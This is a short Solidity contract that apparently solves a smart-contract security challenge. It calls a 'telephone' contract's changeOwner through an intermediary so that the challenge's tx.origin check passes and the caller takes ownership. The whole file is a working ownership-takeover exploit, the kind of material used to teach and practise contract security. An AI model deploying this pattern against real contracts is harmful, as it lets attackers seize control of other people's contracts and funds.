// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.28;


interface Itelephone {
  function changeOwner(address _owner) external;
}

contract solution {
    Itelephone public telephone;
    constructor(address _telephoneAddress) {
        telephone = Itelephone(_telephoneAddress);
    }
    function changeOwner() public {
        telephone.changeOwner(msg.sender);
    }
}
